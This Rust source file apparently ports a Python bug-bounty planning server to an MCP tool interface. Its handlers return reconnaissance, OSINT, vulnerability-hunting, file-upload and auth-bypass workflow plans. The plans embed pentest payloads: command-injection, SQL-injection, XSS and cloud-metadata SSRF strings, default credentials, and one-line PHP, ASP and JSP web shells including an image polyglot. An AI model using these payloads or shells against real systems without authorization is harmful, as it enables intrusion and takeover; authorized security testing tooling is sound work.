//! Bug bounty workflow manager — a faithful port of `BugBountyWorkflowManager`
//! and `FileUploadTestingFramework` from the upstream Python server, and their
//! six `/api/bugbounty/*` handlers.
//!
//! These handlers build workflow *plans* only — ordered phases, tool sequences,
//! priorities, time estimates and test scenarios. They never execute a tool;
//! each returns `{success, workflow|assessment, timestamp}`. The phase data,
//! vulnerability priorities, test payloads and JSON response shapes mirror the
//! Python source exactly.
//!
//! Param-shape note: the upstream MCP client splits comma-strings (`scope`,
//! `out_of_scope`, `priority_vulns`) into lists before POSTing, while Scythe's
//! MCP bridge forwards arguments verbatim. So these endpoints accept either a
//! JSON array (used directly) or a comma-separated string (split, trimmed, with
//! empties dropped), reproducing the client's effect end-to-end.

use axum::{
    extract::State,
    http::StatusCode,
    response::{IntoResponse, Response},
    routing::post,
    Json, Router,
};
use serde_json::{json, Map, Value};

use crate::mcp::{Method, Param, ToolDef, Ty};
use crate::server::Shared;
use crate::tools::Params;

// ─── BugBountyTarget ────────────────────────────────────────────────────────

/// Bug bounty target information. Mirrors the upstream dataclass; the workflow
/// builders consume `domain` and `priority_vulns`, while `scope`,
/// `out_of_scope`, `program_type` and `bounty_range` are carried for fidelity
/// (accepted by the handlers but not reflected in the generated plans upstream).
#[allow(dead_code)]
struct BugBountyTarget {
    domain: String,
    scope: Vec<String>,
    out_of_scope: Vec<String>,
    program_type: String,
    priority_vulns: Vec<String>,
    bounty_range: String,
}

/// Upstream default for `priority_vulns`.
fn default_priority_vulns() -> Vec<String> {
    ["rce", "sqli", "xss", "idor", "ssrf"]
        .iter()
        .map(|s| s.to_string())
        .collect()
}

// ─── BugBountyWorkflowManager ───────────────────────────────────────────────

/// `high_impact_vulns`: (type, priority, tools, payload type).
fn high_impact_vulns() -> &'static [(&'static str, i64, &'static [&'static str], &'static str)] {
    &[
        (
            "rce",
            10,
            &["nuclei", "jaeles", "sqlmap"],
            "command_injection",
        ),
        ("sqli", 9, &["sqlmap", "nuclei"], "sql_injection"),
        ("ssrf", 8, &["nuclei", "ffuf"], "ssrf"),
        ("idor", 8, &["arjun", "paramspider", "ffuf"], "idor"),
        ("xss", 7, &["dalfox", "nuclei"], "xss"),
        ("lfi", 7, &["ffuf", "nuclei"], "lfi"),
        ("xxe", 6, &["nuclei"], "xxe"),
        ("csrf", 5, &["nuclei"], "csrf"),
    ]
}

fn vuln_config(
    vuln_type: &str,
) -> Option<&'static (&'static str, i64, &'static [&'static str], &'static str)> {
    high_impact_vulns()
        .iter()
        .find(|(t, _, _, _)| *t == vuln_type)
}

/// Create comprehensive reconnaissance workflow for bug bounty.
fn create_reconnaissance_workflow(target: &BugBountyTarget) -> Value {
    let domain = &target.domain;
    let phases = json!([
        {
            "name": "subdomain_discovery",
            "description": "Comprehensive subdomain enumeration",
            "tools": [
                {"tool": "amass", "params": {"domain": domain, "mode": "enum"}},
                {"tool": "subfinder", "params": {"domain": domain, "silent": true}},
                {"tool": "assetfinder", "params": {"domain": domain}}
            ],
            "expected_outputs": ["subdomains.txt"],
            "estimated_time": 300
        },
        {
            "name": "http_service_discovery",
            "description": "Identify live HTTP services",
            "tools": [
                {"tool": "httpx", "params": {"probe": true, "tech_detect": true, "status_code": true}},
                {"tool": "nuclei", "params": {"tags": "tech", "severity": "info"}}
            ],
            "expected_outputs": ["live_hosts.txt", "technologies.json"],
            "estimated_time": 180
        },
        {
            "name": "content_discovery",
            "description": "Discover hidden content and endpoints",
            "tools": [
                {"tool": "katana", "params": {"depth": 3, "js_crawl": true}},
                {"tool": "gau", "params": {"include_subs": true}},
                {"tool": "waybackurls", "params": {}},
                {"tool": "dirsearch", "params": {"extensions": "php,html,js,txt,json,xml"}}
            ],
            "expected_outputs": ["endpoints.txt", "js_files.txt"],
            "estimated_time": 600
        },
        {
            "name": "parameter_discovery",
            "description": "Discover hidden parameters",
            "tools": [
                {"tool": "paramspider", "params": {"level": 2}},
                {"tool": "arjun", "params": {"method": "GET,POST", "stable": true}},
                {"tool": "x8", "params": {"method": "GET"}}
            ],
            "expected_outputs": ["parameters.txt"],
            "estimated_time": 240
        }
    ]);

    let phase_list = phases.as_array().unwrap();
    let estimated_time: i64 = phase_list
        .iter()
        .map(|p| p["estimated_time"].as_i64().unwrap_or(0))
        .sum();
    let tools_count: usize = phase_list
        .iter()
        .map(|p| p["tools"].as_array().map(|a| a.len()).unwrap_or(0))
        .sum();

    json!({
        "target": domain,
        "phases": phases,
        "estimated_time": estimated_time,
        "tools_count": tools_count,
    })
}

/// Create vulnerability hunting workflow prioritized by impact.
fn create_vulnerability_hunting_workflow(target: &BugBountyTarget) -> Value {
    // Sort by priority descending; stable, so ties keep the input order
    // (mirrors Python's stable `sorted(..., reverse=True)`).
    let mut sorted_vulns = target.priority_vulns.clone();
    sorted_vulns.sort_by(|a, b| {
        let pa = vuln_config(a).map(|c| c.1).unwrap_or(0);
        let pb = vuln_config(b).map(|c| c.1).unwrap_or(0);
        pb.cmp(&pa)
    });

    let mut vulnerability_tests: Vec<Value> = Vec::new();
    let mut estimated_time: i64 = 0;
    let mut priority_score: i64 = 0;

    for vuln_type in &sorted_vulns {
        if let Some((_, priority, tools, payloads)) = vuln_config(vuln_type) {
            let test_time = priority * 30; // Higher priority = more time
            vulnerability_tests.push(json!({
                "vulnerability_type": vuln_type,
                "priority": priority,
                "tools": tools,
                "payload_type": payloads,
                "test_scenarios": get_test_scenarios(vuln_type),
                "estimated_time": test_time,
            }));
            estimated_time += test_time;
            priority_score += priority;
        }
    }

    json!({
        "target": target.domain,
        "vulnerability_tests": vulnerability_tests,
        "estimated_time": estimated_time,
        "priority_score": priority_score,
    })
}

/// Specific test scenarios per vulnerability type (empty list when unknown).
fn get_test_scenarios(vuln_type: &str) -> Value {
    match vuln_type {
        "rce" => json!([
            {"name": "Command Injection", "payloads": ["$(whoami)", "`id`", ";ls -la"]},
            {"name": "Code Injection", "payloads": ["<?php system($_GET['cmd']); ?>"]},
            {"name": "Template Injection", "payloads": ["{{7*7}}", "${7*7}", "#{7*7}"]}
        ]),
        "sqli" => json!([
            {"name": "Union-based SQLi", "payloads": ["' UNION SELECT 1,2,3--", "' OR 1=1--"]},
            {"name": "Boolean-based SQLi", "payloads": ["' AND 1=1--", "' AND 1=2--"]},
            {"name": "Time-based SQLi", "payloads": ["'; WAITFOR DELAY '00:00:05'--", "' AND SLEEP(5)--"]}
        ]),
        "xss" => json!([
            {"name": "Reflected XSS", "payloads": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>"]},
            {"name": "Stored XSS", "payloads": ["<script>alert('XSS')</script>"]},
            {"name": "DOM XSS", "payloads": ["javascript:alert(1)", "#<script>alert(1)</script>"]}
        ]),
        "ssrf" => json!([
            {"name": "Internal Network", "payloads": ["http://127.0.0.1:80", "http://localhost:22"]},
            {"name": "Cloud Metadata", "payloads": ["http://169.254.169.254/latest/meta-data/"]},
            {"name": "DNS Exfiltration", "payloads": ["http://burpcollaborator.net"]}
        ]),
        "idor" => json!([
            {"name": "Numeric IDOR", "payloads": ["id=1", "id=2", "id=../1"]},
            {"name": "UUID IDOR", "payloads": ["uuid=00000000-0000-0000-0000-000000000001"]},
            {"name": "Encoded IDOR", "payloads": ["id=MQ==", "id=Mg=="]}
        ]),
        _ => json!([]),
    }
}

/// Create business logic testing workflow.
fn create_business_logic_testing_workflow(target: &BugBountyTarget) -> Value {
    json!({
        "target": target.domain,
        "business_logic_tests": [
            {
                "category": "Authentication Bypass",
                "tests": [
                    {"name": "Password Reset Token Reuse", "method": "manual"},
                    {"name": "JWT Algorithm Confusion", "method": "automated", "tool": "jwt_tool"},
                    {"name": "Session Fixation", "method": "manual"},
                    {"name": "OAuth Flow Manipulation", "method": "manual"}
                ]
            },
            {
                "category": "Authorization Flaws",
                "tests": [
                    {"name": "Horizontal Privilege Escalation", "method": "automated", "tool": "arjun"},
                    {"name": "Vertical Privilege Escalation", "method": "manual"},
                    {"name": "Role-based Access Control Bypass", "method": "manual"}
                ]
            },
            {
                "category": "Business Process Manipulation",
                "tests": [
                    {"name": "Race Conditions", "method": "automated", "tool": "race_the_web"},
                    {"name": "Price Manipulation", "method": "manual"},
                    {"name": "Quantity Limits Bypass", "method": "manual"},
                    {"name": "Workflow State Manipulation", "method": "manual"}
                ]
            },
            {
                "category": "Input Validation Bypass",
                "tests": [
                    {"name": "File Upload Restrictions", "method": "automated", "tool": "upload_scanner"},
                    {"name": "Content-Type Bypass", "method": "manual"},
                    {"name": "Size Limit Bypass", "method": "manual"}
                ]
            }
        ],
        "estimated_time": 480,
        "manual_testing_required": true,
    })
}

/// Create OSINT gathering workflow.
fn create_osint_workflow(target: &BugBountyTarget) -> Value {
    let domain = &target.domain;
    json!({
        "target": domain,
        "osint_phases": [
            {
                "name": "Domain Intelligence",
                "tools": [
                    {"tool": "whois", "params": {"domain": domain}},
                    {"tool": "dnsrecon", "params": {"domain": domain}},
                    {"tool": "certificate_transparency", "params": {"domain": domain}}
                ]
            },
            {
                "name": "Social Media Intelligence",
                "tools": [
                    {"tool": "sherlock", "params": {"username": "target_company"}},
                    {"tool": "social_mapper", "params": {"company": domain}},
                    {"tool": "linkedin_scraper", "params": {"company": domain}}
                ]
            },
            {
                "name": "Email Intelligence",
                "tools": [
                    {"tool": "hunter_io", "params": {"domain": domain}},
                    {"tool": "haveibeenpwned", "params": {"domain": domain}},
                    {"tool": "email_validator", "params": {"domain": domain}}
                ]
            },
            {
                "name": "Technology Intelligence",
                "tools": [
                    {"tool": "builtwith", "params": {"domain": domain}},
                    {"tool": "wappalyzer", "params": {"domain": domain}},
                    {"tool": "shodan", "params": {"query": format!("hostname:{domain}")}}
                ]
            }
        ],
        "estimated_time": 240,
        "intelligence_types": ["technical", "social", "business", "infrastructure"],
    })
}

// ─── FileUploadTestingFramework ─────────────────────────────────────────────

/// Bypass techniques enumerated by the framework.
const BYPASS_TECHNIQUES: &[&str] = &[
    "double_extension",
    "null_byte",
    "content_type_spoofing",
    "magic_bytes",
    "case_variation",
    "special_characters",
];

/// Generate various test files for upload testing.
fn generate_test_files() -> Value {
    json!({
        "web_shells": [
            {"name": "simple_php_shell.php", "content": "<?php system($_GET['cmd']); ?>"},
            {"name": "asp_shell.asp", "content": "<%eval request(\"cmd\")%>"},
            {"name": "jsp_shell.jsp", "content": "<%Runtime.getRuntime().exec(request.getParameter(\"cmd\"));%>"}
        ],
        "bypass_files": [
            {"name": "shell.php.txt", "technique": "double_extension"},
            {"name": "shell.php%00.txt", "technique": "null_byte"},
            {"name": "shell.PhP", "technique": "case_variation"},
            {"name": "shell.php.", "technique": "trailing_dot"}
        ],
        "polyglot_files": [
            {"name": "polyglot.jpg", "content": "GIF89a<?php system($_GET['cmd']); ?>", "technique": "image_polyglot"}
        ]
    })
}

/// Create comprehensive file upload testing workflow.
fn create_upload_testing_workflow(target_url: &str) -> Value {
    json!({
        "target": target_url,
        "test_phases": [
            {
                "name": "reconnaissance",
                "description": "Identify upload endpoints",
                "tools": ["katana", "gau", "paramspider"],
                "expected_findings": ["upload_forms", "api_endpoints"]
            },
            {
                "name": "baseline_testing",
                "description": "Test legitimate file uploads",
                "test_files": ["image.jpg", "document.pdf", "text.txt"],
                "observations": ["response_codes", "file_locations", "naming_conventions"]
            },
            {
                "name": "malicious_upload_testing",
                "description": "Test malicious file uploads",
                "test_files": generate_test_files(),
                "bypass_techniques": BYPASS_TECHNIQUES
            },
            {
                "name": "post_upload_verification",
                "description": "Verify uploaded files and test execution",
                "actions": ["file_access_test", "execution_test", "path_traversal_test"]
            }
        ],
        "estimated_time": 360,
        "risk_level": "high",
    })
}

// ─── Comprehensive assessment ───────────────────────────────────────────────

fn create_comprehensive_assessment(
    target: &BugBountyTarget,
    include_osint: bool,
    include_business_logic: bool,
) -> Value {
    let reconnaissance = create_reconnaissance_workflow(target);
    let vulnerability_hunting = create_vulnerability_hunting_workflow(target);
    let osint = if include_osint {
        Some(create_osint_workflow(target))
    } else {
        None
    };
    let business_logic = if include_business_logic {
        Some(create_business_logic_testing_workflow(target))
    } else {
        None
    };

    // Totals span the workflow dicts only (the string `target` is skipped),
    // and are computed before `summary` is added.
    let workflows: Vec<&Value> = std::iter::once(&reconnaissance)
        .chain(std::iter::once(&vulnerability_hunting))
        .chain(osint.iter())
        .chain(business_logic.iter())
        .collect();

    let total_estimated_time: i64 = workflows
        .iter()
        .map(|w| w.get("estimated_time").and_then(Value::as_i64).unwrap_or(0))
        .sum();
    let total_tools: i64 = workflows
        .iter()
        .map(|w| w.get("tools_count").and_then(Value::as_i64).unwrap_or(0))
        .sum();
    let workflow_count = workflows.len();
    let priority_score = vulnerability_hunting
        .get("priority_score")
        .and_then(Value::as_i64)
        .unwrap_or(0);
    drop(workflows);

    let mut assessment = Map::new();
    assessment.insert("target".into(), json!(target.domain));
    assessment.insert("reconnaissance".into(), reconnaissance);
    assessment.insert("vulnerability_hunting".into(), vulnerability_hunting);
    if let Some(o) = osint {
        assessment.insert("osint".into(), o);
    }
    if let Some(b) = business_logic {
        assessment.insert("business_logic".into(), b);
    }
    assessment.insert(
        "summary".into(),
        json!({
            "total_estimated_time": total_estimated_time,
            "total_tools": total_tools,
            "workflow_count": workflow_count,
            "priority_score": priority_score,
        }),
    );

    Value::Object(assessment)
}

// ─── Param-shape helpers ────────────────────────────────────────────────────

/// A comma-string → list param (`data.get(key, [])` upstream, with the MCP
/// client's `str.split(",")` folded in). Arrays pass through; strings are split
/// on commas, trimmed, with empty pieces dropped.
fn list_param(p: &Params, key: &str) -> Vec<String> {
    match p.0.get(key) {
        Some(Value::Array(a)) => a.iter().map(value_to_string).collect(),
        Some(Value::String(s)) => split_csv(s),
        _ => Vec::new(),
    }
}

/// `priority_vulns`: like [`list_param`] but defaults to the upstream five-item
/// list when the key is absent or null.
fn priority_vulns_param(p: &Params) -> Vec<String> {
    match p.0.get("priority_vulns") {
        Some(Value::Array(a)) => a.iter().map(value_to_string).collect(),
        Some(Value::String(s)) => split_csv(s),
        _ => default_priority_vulns(),
    }
}

fn split_csv(s: &str) -> Vec<String> {
    s.split(',')
        .map(str::trim)
        .filter(|x| !x.is_empty())
        .map(|x| x.to_string())
        .collect()
}

fn value_to_string(v: &Value) -> String {
    match v {
        Value::String(s) => s.clone(),
        other => other.to_string(),
    }
}

// ─── HTTP handlers ──────────────────────────────────────────────────────────

fn now_ts() -> String {
    chrono::Local::now().to_rfc3339()
}

fn bad(msg: &str) -> Response {
    (StatusCode::BAD_REQUEST, Json(json!({ "error": msg }))).into_response()
}

fn workflow_response(workflow: Value) -> Response {
    Json(json!({
        "success": true,
        "workflow": workflow,
        "timestamp": now_ts(),
    }))
    .into_response()
}

async fn reconnaissance_workflow(State(_): State<Shared>, Json(body): Json<Value>) -> Response {
    let p = Params::from_value(body);
    if !p.0.contains_key("domain") {
        return bad("Domain is required");
    }
    let target = BugBountyTarget {
        domain: p.get("domain", ""),
        scope: list_param(&p, "scope"),
        out_of_scope: list_param(&p, "out_of_scope"),
        program_type: p.get("program_type", "web"),
        priority_vulns: default_priority_vulns(),
        bounty_range: "unknown".into(),
    };
    workflow_response(create_reconnaissance_workflow(&target))
}

async fn vulnerability_hunting_workflow(
    State(_): State<Shared>,
    Json(body): Json<Value>,
) -> Response {
    let p = Params::from_value(body);
    if !p.0.contains_key("domain") {
        return bad("Domain is required");
    }
    let target = BugBountyTarget {
        domain: p.get("domain", ""),
        scope: Vec::new(),
        out_of_scope: Vec::new(),
        program_type: "web".into(),
        priority_vulns: priority_vulns_param(&p),
        bounty_range: p.get("bounty_range", "unknown"),
    };
    workflow_response(create_vulnerability_hunting_workflow(&target))
}

async fn business_logic_workflow(State(_): State<Shared>, Json(body): Json<Value>) -> Response {
    let p = Params::from_value(body);
    if !p.0.contains_key("domain") {
        return bad("Domain is required");
    }
    let target = BugBountyTarget {
        domain: p.get("domain", ""),
        scope: Vec::new(),
        out_of_scope: Vec::new(),
        program_type: p.get("program_type", "web"),
        priority_vulns: default_priority_vulns(),
        bounty_range: "unknown".into(),
    };
    workflow_response(create_business_logic_testing_workflow(&target))
}

async fn osint_workflow(State(_): State<Shared>, Json(body): Json<Value>) -> Response {
    let p = Params::from_value(body);
    if !p.0.contains_key("domain") {
        return bad("Domain is required");
    }
    let target = BugBountyTarget {
        domain: p.get("domain", ""),
        scope: Vec::new(),
        out_of_scope: Vec::new(),
        program_type: "web".into(),
        priority_vulns: default_priority_vulns(),
        bounty_range: "unknown".into(),
    };
    workflow_response(create_osint_workflow(&target))
}

async fn file_upload_testing(State(_): State<Shared>, Json(body): Json<Value>) -> Response {
    let p = Params::from_value(body);
    if !p.0.contains_key("target_url") {
        return bad("Target URL is required");
    }
    let target_url = p.get("target_url", "");
    let mut workflow = create_upload_testing_workflow(&target_url);
    if let Value::Object(ref mut m) = workflow {
        m.insert("test_files".into(), generate_test_files());
    }
    workflow_response(workflow)
}

async fn comprehensive_assessment(State(_): State<Shared>, Json(body): Json<Value>) -> Response {
    let p = Params::from_value(body);
    if !p.0.contains_key("domain") {
        return bad("Domain is required");
    }
    let include_osint = p.flag("include_osint", true);
    let include_business_logic = p.flag("include_business_logic", true);
    let target = BugBountyTarget {
        domain: p.get("domain", ""),
        scope: list_param(&p, "scope"),
        out_of_scope: Vec::new(),
        program_type: "web".into(),
        priority_vulns: priority_vulns_param(&p),
        bounty_range: "unknown".into(),
    };
    let assessment =
        create_comprehensive_assessment(&target, include_osint, include_business_logic);
    Json(json!({
        "success": true,
        "assessment": assessment,
        "timestamp": now_ts(),
    }))
    .into_response()
}

async fn authentication_bypass_testing(
    State(_): State<Shared>,
    Json(body): Json<Value>,
) -> Response {
    let p = Params::from_value(body);
    if !p.0.contains_key("target_url") {
        return bad("Target URL is required");
    }
    let target_url = p.get("target_url", "");
    let auth_type = p.get("auth_type", "form");
    workflow_response(create_auth_bypass_workflow(&target_url, &auth_type))
}

/// Authentication-bypass testing workflow: a methodology checklist of known
/// bypass techniques for the given auth type. A faithful port of upstream
/// `bugbounty_authentication_bypass_testing` — reference technique names and
/// descriptions (standard pentest methodology), not executable exploits; the
/// workflow stays `manual_testing_required`. Unknown auth types yield an empty
/// technique list (upstream's dict `.get(auth_type, [])`).
fn create_auth_bypass_workflow(target_url: &str, auth_type: &str) -> Value {
    let bypass_techniques = match auth_type {
        "form" => json!([
            {"technique": "SQL Injection", "payloads": ["admin'--", "' OR '1'='1'--"]},
            {"technique": "Default Credentials", "payloads": ["admin:admin", "admin:password"]},
            {"technique": "Password Reset", "description": "Test password reset token reuse and manipulation"},
            {"technique": "Session Fixation", "description": "Test session ID prediction and fixation"}
        ]),
        "jwt" => json!([
            {"technique": "Algorithm Confusion", "description": "Change RS256 to HS256"},
            {"technique": "None Algorithm", "description": "Set algorithm to 'none'"},
            {"technique": "Key Confusion", "description": "Use public key as HMAC secret"},
            {"technique": "Token Manipulation", "description": "Modify claims and resign token"}
        ]),
        "oauth" => json!([
            {"technique": "Redirect URI Manipulation", "description": "Test open redirect in redirect_uri"},
            {"technique": "State Parameter", "description": "Test CSRF via missing/weak state parameter"},
            {"technique": "Code Reuse", "description": "Test authorization code reuse"},
            {"technique": "Client Secret", "description": "Test for exposed client secrets"}
        ]),
        "saml" => json!([
            {"technique": "XML Signature Wrapping", "description": "Manipulate SAML assertions"},
            {"technique": "XML External Entity", "description": "Test XXE in SAML requests"},
            {"technique": "Replay Attacks", "description": "Test assertion replay"},
            {"technique": "Signature Bypass", "description": "Test signature validation bypass"}
        ]),
        _ => json!([]),
    };
    json!({
        "target": target_url,
        "auth_type": auth_type,
        "bypass_techniques": bypass_techniques,
        "testing_phases": [
            {"phase": "reconnaissance", "description": "Identify authentication mechanisms"},
            {"phase": "baseline_testing", "description": "Test normal authentication flow"},
            {"phase": "bypass_testing", "description": "Apply bypass techniques"},
            {"phase": "privilege_escalation", "description": "Test for privilege escalation"}
        ],
        "estimated_time": 240,
        "manual_testing_required": true,
    })
}

pub fn router() -> Router<Shared> {
    Router::new()
        .route(
            "/api/bugbounty/reconnaissance-workflow",
            post(reconnaissance_workflow),
        )
        .route(
            "/api/bugbounty/vulnerability-hunting-workflow",
            post(vulnerability_hunting_workflow),
        )
        .route(
            "/api/bugbounty/business-logic-workflow",
            post(business_logic_workflow),
        )
        .route("/api/bugbounty/osint-workflow", post(osint_workflow))
        .route(
            "/api/bugbounty/file-upload-testing",
            post(file_upload_testing),
        )
        .route(
            "/api/bugbounty/comprehensive-assessment",
            post(comprehensive_assessment),
        )
        .route(
            "/api/bugbounty/authentication-bypass-testing",
            post(authentication_bypass_testing),
        )
}

// ─── MCP tool definitions ───────────────────────────────────────────────────

static RECON_PARAMS: &[Param] = &[
    Param {
        name: "domain",
        ty: Ty::Str,
        required: true,
        desc: "Target domain for bug bounty.",
    },
    Param {
        name: "scope",
        ty: Ty::Str,
        required: false,
        desc: "Comma-separated list of in-scope domains/IPs.",
    },
    Param {
        name: "out_of_scope",
        ty: Ty::Str,
        required: false,
        desc: "Comma-separated list of out-of-scope domains/IPs.",
    },
    Param {
        name: "program_type",
        ty: Ty::Str,
        required: false,
        desc: "Type of program (web, api, mobile, iot).",
    },
];

static VULN_HUNT_PARAMS: &[Param] = &[
    Param {
        name: "domain",
        ty: Ty::Str,
        required: true,
        desc: "Target domain for bug bounty.",
    },
    Param {
        name: "priority_vulns",
        ty: Ty::Str,
        required: false,
        desc: "Comma-separated list of priority vulnerability types.",
    },
    Param {
        name: "bounty_range",
        ty: Ty::Str,
        required: false,
        desc: "Expected bounty range (low, medium, high, critical).",
    },
];

static BUSINESS_LOGIC_PARAMS: &[Param] = &[
    Param {
        name: "domain",
        ty: Ty::Str,
        required: true,
        desc: "Target domain for bug bounty.",
    },
    Param {
        name: "program_type",
        ty: Ty::Str,
        required: false,
        desc: "Type of program (web, api, mobile).",
    },
];

static OSINT_PARAMS: &[Param] = &[Param {
    name: "domain",
    ty: Ty::Str,
    required: true,
    desc: "Target domain for OSINT gathering.",
}];

static FILE_UPLOAD_PARAMS: &[Param] = &[Param {
    name: "target_url",
    ty: Ty::Str,
    required: true,
    desc: "Target URL with file upload functionality.",
}];

static COMPREHENSIVE_PARAMS: &[Param] = &[
    Param {
        name: "domain",
        ty: Ty::Str,
        required: true,
        desc: "Target domain for bug bounty.",
    },
    Param {
        name: "scope",
        ty: Ty::Str,
        required: false,
        desc: "Comma-separated list of in-scope domains/IPs.",
    },
    Param {
        name: "priority_vulns",
        ty: Ty::Str,
        required: false,
        desc: "Comma-separated list of priority vulnerability types.",
    },
    Param {
        name: "include_osint",
        ty: Ty::Bool,
        required: false,
        desc: "Include OSINT gathering workflow.",
    },
    Param {
        name: "include_business_logic",
        ty: Ty::Bool,
        required: false,
        desc: "Include business logic testing workflow.",
    },
];

static AUTH_BYPASS_PARAMS: &[Param] = &[
    Param {
        name: "target_url",
        ty: Ty::Str,
        required: true,
        desc: "Target URL with authentication.",
    },
    Param {
        name: "auth_type",
        ty: Ty::Str,
        required: false,
        desc: "Type of authentication (form, jwt, oauth, saml).",
    },
];

pub static MCP_TOOLS: &[ToolDef] = &[
    ToolDef {
        name: "bugbounty_reconnaissance_workflow",
        desc: "Create a comprehensive reconnaissance workflow for bug bounty hunting.",
        method: Method::Post,
        path: "/api/bugbounty/reconnaissance-workflow",
        params: RECON_PARAMS,
    },
    ToolDef {
        name: "bugbounty_vulnerability_hunting",
        desc: "Create a vulnerability hunting workflow prioritized by impact and bounty potential.",
        method: Method::Post,
        path: "/api/bugbounty/vulnerability-hunting-workflow",
        params: VULN_HUNT_PARAMS,
    },
    ToolDef {
        name: "bugbounty_business_logic_testing",
        desc: "Create a business logic testing workflow for advanced bug bounty hunting.",
        method: Method::Post,
        path: "/api/bugbounty/business-logic-workflow",
        params: BUSINESS_LOGIC_PARAMS,
    },
    ToolDef {
        name: "bugbounty_osint_gathering",
        desc: "Create an OSINT gathering workflow for bug bounty reconnaissance.",
        method: Method::Post,
        path: "/api/bugbounty/osint-workflow",
        params: OSINT_PARAMS,
    },
    ToolDef {
        name: "bugbounty_file_upload_testing",
        desc: "Create a file upload vulnerability testing workflow with bypass techniques.",
        method: Method::Post,
        path: "/api/bugbounty/file-upload-testing",
        params: FILE_UPLOAD_PARAMS,
    },
    ToolDef {
        name: "bugbounty_comprehensive_assessment",
        desc: "Create a comprehensive bug bounty assessment combining all specialized workflows.",
        method: Method::Post,
        path: "/api/bugbounty/comprehensive-assessment",
        params: COMPREHENSIVE_PARAMS,
    },
    ToolDef {
        name: "bugbounty_authentication_bypass_testing",
        desc:
            "Create an authentication bypass testing workflow (form, jwt, oauth, saml techniques).",
        method: Method::Post,
        path: "/api/bugbounty/authentication-bypass-testing",
        params: AUTH_BYPASS_PARAMS,
    },
];

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::Engine;
    use axum::body::Body;
    use axum::http::Request as HttpRequest;
    use std::sync::Arc;
    use tower::ServiceExt; // for `oneshot`

    fn target(domain: &str) -> BugBountyTarget {
        BugBountyTarget {
            domain: domain.into(),
            scope: Vec::new(),
            out_of_scope: Vec::new(),
            program_type: "web".into(),
            priority_vulns: default_priority_vulns(),
            bounty_range: "unknown".into(),
        }
    }

    #[test]
    fn recon_workflow_has_phases_tools_and_totals() {
        let wf = create_reconnaissance_workflow(&target("example.com"));
        assert_eq!(wf["target"], "example.com");
        let phases = wf["phases"].as_array().unwrap();
        let names: Vec<&str> = phases.iter().map(|p| p["name"].as_str().unwrap()).collect();
        assert_eq!(
            names,
            vec![
                "subdomain_discovery",
                "http_service_discovery",
                "content_discovery",
                "parameter_discovery",
            ]
        );
        // amass leads the first phase; totals mirror the upstream sums.
        assert_eq!(phases[0]["tools"][0]["tool"], "amass");
        assert_eq!(wf["tools_count"], 12);
        assert_eq!(wf["estimated_time"], 1320);
        assert!(!wf.to_string().to_lowercase().contains("hexstrike"));
    }

    #[test]
    fn vuln_hunting_orders_by_priority_and_scores() {
        // Unordered input; rce(10) must sort ahead of xss(7) ahead of csrf(5).
        let mut t = target("example.com");
        t.priority_vulns = vec!["xss".into(), "rce".into(), "csrf".into()];
        let wf = create_vulnerability_hunting_workflow(&t);
        let tests = wf["vulnerability_tests"].as_array().unwrap();
        let types: Vec<&str> = tests
            .iter()
            .map(|v| v["vulnerability_type"].as_str().unwrap())
            .collect();
        assert_eq!(types, vec!["rce", "xss", "csrf"]);
        assert_eq!(wf["priority_score"], 10 + 7 + 5);
        assert_eq!(wf["estimated_time"], (10 + 7 + 5) * 30);
        assert_eq!(tests[0]["test_scenarios"].as_array().unwrap().len(), 3);
    }

    #[test]
    fn string_scope_is_split_trimmed_and_emptied() {
        let p = Params::from_value(json!({"scope": "*.example.com, api.example.com , "}));
        assert_eq!(
            list_param(&p, "scope"),
            vec!["*.example.com".to_string(), "api.example.com".to_string()]
        );
        // An array passes through unchanged.
        let p2 = Params::from_value(json!({"scope": ["a.com", "b.com"]}));
        assert_eq!(list_param(&p2, "scope"), vec!["a.com", "b.com"]);
    }

    #[test]
    fn auth_bypass_selects_techniques_by_type() {
        let wf = create_auth_bypass_workflow("https://ex.com/login", "jwt");
        assert_eq!(wf["auth_type"], "jwt");
        assert_eq!(wf["target"], "https://ex.com/login");
        assert_eq!(wf["estimated_time"], 240);
        assert_eq!(wf["manual_testing_required"], true);
        let techs = wf["bypass_techniques"].as_array().unwrap();
        assert_eq!(techs.len(), 4);
        assert_eq!(techs[0]["technique"], "Algorithm Confusion");
        assert_eq!(wf["testing_phases"].as_array().unwrap().len(), 4);
        // Unknown auth type -> empty technique list (upstream dict .get default).
        let wf2 = create_auth_bypass_workflow("x", "biometric");
        assert_eq!(wf2["bypass_techniques"].as_array().unwrap().len(), 0);
        assert!(!wf.to_string().to_lowercase().contains("hexstrike"));
    }

    #[tokio::test]
    async fn recon_requires_domain() {
        let app = router().with_state(Arc::new(Engine::new()));
        let resp = app
            .oneshot(
                HttpRequest::builder()
                    .method("POST")
                    .uri("/api/bugbounty/reconnaissance-workflow")
                    .header("content-type", "application/json")
                    .body(Body::from("{}"))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
        let bytes = axum::body::to_bytes(resp.into_body(), 1 << 20)
            .await
            .unwrap();
        let body: Value = serde_json::from_slice(&bytes).unwrap();
        assert_eq!(body["error"], "Domain is required");
    }
}
